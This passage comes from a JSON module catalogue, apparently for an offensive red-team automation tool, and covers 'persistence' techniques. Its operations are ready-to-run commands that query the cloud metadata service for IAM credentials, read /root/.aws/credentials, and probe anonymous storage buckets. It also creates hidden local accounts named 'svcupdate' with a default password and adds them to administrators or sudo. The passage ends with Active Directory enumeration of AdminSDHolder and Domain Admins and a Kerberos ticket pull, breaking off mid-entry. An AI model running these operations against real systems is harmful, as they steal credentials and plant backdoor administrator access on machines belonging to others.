          "type": "text",
          "required": false,
          "default": "us-east-1"
        }
      ],
      "operations": [
        {
          "name": "S3 Anon Bucket List",
          "label": "S3 Anon Bucket List",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_s3_anon_bucket_list_aws.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "aws",
          "args": [
            "s3",
            "ls",
            "s3://{bucket}",
            "--no-sign-request",
            "--region",
            "{region}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "S3 Anon Object Probe",
          "label": "S3 Anon Object Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_s3_anon_object_probe_aws.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "aws",
          "args": [
            "s3",
            "ls",
            "s3://{bucket}/backups/",
            "--no-sign-request",
            "--region",
            "{region}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "S3 Website Probe",
          "label": "S3 Website Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_s3_website_probe_curl.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "http://{bucket}.s3-website-{region}.amazonaws.com/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "S3 REST Probe",
          "label": "S3 REST Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_s3_rest_probe_curl.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "https://{bucket}.s3.amazonaws.com/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Azure Blob Probe",
          "label": "Azure Blob Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_azure_blob_probe_curl.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "https://{bucket}.blob.core.windows.net/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "GCS Probe",
          "label": "GCS Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_gcs_probe_curl.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "https://{bucket}.storage.googleapis.com/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "IMDS Cred Fetch",
          "label": "IMDS Cred Fetch",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_imds_cred_fetch_curl.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "--connect-timeout",
            "3",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "IMDS Role Cred Pull",
          "label": "IMDS Role Cred Pull",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_imds_role_cred_pull_curl.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "--connect-timeout",
            "3",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/tsrole"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "IMDSv2 Token Request",
          "label": "IMDSv2 Token Request",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_imdsv2_token_request_curl.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-X",
            "PUT",
            "-H",
            "X-aws-ec2-metadata-token-ttl-seconds: 300",
            "http://169.254.169.254/latest/api/token"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "AWS Creds Readback",
          "label": "AWS Creds Readback",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_aws_creds_readback_cat.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/root/.aws/credentials"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "AWS Config Readback",
          "label": "AWS Config Readback",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_aws_config_readback_cat.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/root/.aws/config"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cloud Env Snapshot",
          "label": "Cloud Env Snapshot",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cloud_persistence_cloud_env_snapshot_env.txt",
          "inputs": [
            {
              "key": "bucket",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bucket"
            },
            {
              "key": "region",
              "type": "text",
              "required": false,
              "default": "",
              "help": "region"
            }
          ],
          "runner": "script",
          "binary": "env",
          "args": [],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.backdoor-user",
      "phase": "persistence",
      "label": "BACKDOOR USER",
      "summary": "Create and verify hidden local accounts for persistent access",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        },
        {
          "key": "backdoor-user",
          "type": "text",
          "required": false,
          "default": "svcupdate"
        },
        {
          "key": "backdoor-pass",
          "type": "password",
          "required": false,
          "default": "Tsec!2024x"
        }
      ],
      "operations": [
        {
          "name": "Windows User Create",
          "label": "Windows User Create",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_windows_user_create_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "net user {backdoor-user} {backdoor-pass} /add"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Admin Group Add",
          "label": "Admin Group Add",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_admin_group_add_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "net localgroup administrators {backdoor-user} /add"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "User Enum Verify",
          "label": "User Enum Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_user_enum_verify_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "net user {backdoor-user}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Backdoor Cred Test",
          "label": "Backdoor Cred Test",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_backdoor_cred_test_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{backdoor-user}",
            "-p",
            "{backdoor-pass}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "User Delete Teardown",
          "label": "User Delete Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_user_delete_teardown_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "net user {backdoor-user} /delete"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Linux User Create",
          "label": "Linux User Create",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_linux_user_create_useradd.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "useradd",
          "args": [
            "-m",
            "-s",
            "/bin/bash",
            "{backdoor-user}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Linux Password Set",
          "label": "Linux Password Set",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_linux_password_set_chpasswd.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "chpasswd",
          "args": [
            "--help"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Sudo Group Add",
          "label": "Sudo Group Add",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_sudo_group_add_usermod.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "usermod",
          "args": [
            "-aG",
            "sudo",
            "{backdoor-user}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Linux User Verify",
          "label": "Linux User Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_linux_user_verify_id.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "id",
          "args": [
            "{backdoor-user}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Linux Backdoor Login Test",
          "label": "Linux Backdoor Login Test",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_linux_backdoor_login_test_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "StrictHostKeyChecking=no",
            "{backdoor-user}@{rhost}",
            "id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Passwd Entry Verify",
          "label": "Passwd Entry Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_passwd_entry_verify_grep.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "{backdoor-user}",
            "/etc/passwd"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Linux User Teardown",
          "label": "Linux User Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_backdoor_user_linux_user_teardown_userdel.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "backdoor-user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-user"
            },
            {
              "key": "backdoor-pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "backdoor-pass"
            }
          ],
          "runner": "script",
          "binary": "userdel",
          "args": [
            "-r",
            "{backdoor-user}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.ldaps-persistence",
      "phase": "persistence",
      "label": "LDAPS PERSISTENCE",
      "summary": "Plant AD objects and adminSDHolder-style persistence",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "domain",
          "type": "domain",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Domain Admin Enum",
          "label": "Domain Admin Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_domain_admin_enum_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "ldap",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--admin-counts"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "GPO Enum",
          "label": "GPO Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_gpo_enum_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "ldap",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--gpo"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "OU Enum",
          "label": "OU Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_ou_enum_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "ldap",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--ou"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "AdminSDHolder Dump",
          "label": "AdminSDHolder Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_adminsdholder_dump_ldapsearch.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "ldapsearch",
          "args": [
            "-x",
            "-H",
            "ldap://{rhost}",
            "-D",
            "{username}@{domain}",
            "-w",
            "{password}",
            "-b",
            "CN=AdminSDHolder,CN=System,DC={domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DA Group Members Pull",
          "label": "DA Group Members Pull",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_da_group_members_pull_ldapsearch.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "ldapsearch",
          "args": [
            "-x",
            "-H",
            "ldap://{rhost}",
            "-D",
            "{username}@{domain}",
            "-w",
            "{password}",
            "-b",
            "DC={domain}",
            "(&(objectClass=group)(cn=Domain Admins))"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Add To Group Probe",
          "label": "Add To Group Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_add_to_group_probe_net.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "net",
          "args": [
            "{domain}/{username}:{password}@{rhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "User Description Check",
          "label": "User Description Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_user_description_check_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "ldap",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--users"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Persistent TGT Pull",
          "label": "Persistent TGT Pull",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_persistent_tgt_pull_gettgt_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
